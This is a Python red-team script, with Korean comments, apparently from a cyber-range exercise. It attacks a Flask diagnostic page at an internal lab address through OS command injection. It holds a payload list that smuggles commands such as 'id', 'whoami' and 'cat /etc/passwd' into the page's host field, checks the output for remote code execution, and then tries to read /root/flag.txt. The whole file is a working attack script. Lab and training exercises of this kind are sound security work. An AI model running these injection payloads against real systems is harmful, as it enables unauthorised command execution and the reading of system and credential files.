"""Path B — 웹 명령 주입 (T1190 + T1059.004).

ubuntu-arena:8080 Flask 진단 페이지의 입력을 통해 OS 명령을 실행한다.
"""

from __future__ import annotations

import os
import requests

from lib.event_bus import publish

TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
PORT = 8080
DIAG_URL = f"http://{TARGET}:{PORT}/diag"

PAYLOADS = [
    "127.0.0.1; id",
    "127.0.0.1; whoami",
    "127.0.0.1 && cat /etc/passwd",
]


def probe_diag() -> bool:
    try:
        r = requests.get(f"http://{TARGET}:{PORT}/", timeout=5)
        return r.status_code == 200
    except Exception:
        return False


def inject_command(cmd: str) -> str | None:
    payload = f"127.0.0.1; {cmd}"
    try:
        r = requests.post(DIAG_URL, data={"host": payload}, timeout=10)
        if r.status_code == 200 and len(r.text) > 0:
            return r.text
    except Exception as e:
        print(f"[red] request failed: {e}")
    return None


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "B", "path": "initial_access"})
    print("[red] Path B — 웹 명령 주입")

    if not probe_diag():
        print("[red] 진단 페이지 접근 불가")
        publish("red.done", {"summary": "진단 페이지 미응답"})
        raise SystemExit(0)

    for p in PAYLOADS:
        print(f"[red] trying: {p}")
        output = inject_command(p.split("; ", 1)[1] if "; " in p else p.split("&& ", 1)[1])
        if output and ("uid=" in output or "www-data" in output or "root:" in output):
            print(f"[red] RCE confirmed: {output[:200]}")
            publish("red.foothold", {"host": "ubuntu-arena", "user": "www-data", "uid": 33, "path": "B"})
            break

    flag_output = inject_command("cat /root/flag.txt 2>/dev/null || echo NO_ACCESS")
    if flag_output and "NO_ACCESS" not in flag_output:
        flag = flag_output.strip()
        print(f"[red] flag: {flag}")
        publish("red.objective", {"flag": flag})
    else:
        print("[red] flag 접근 불가 (www-data 권한 부족)")

    publish("red.done", {"summary": "웹 명령 주입 완료"})
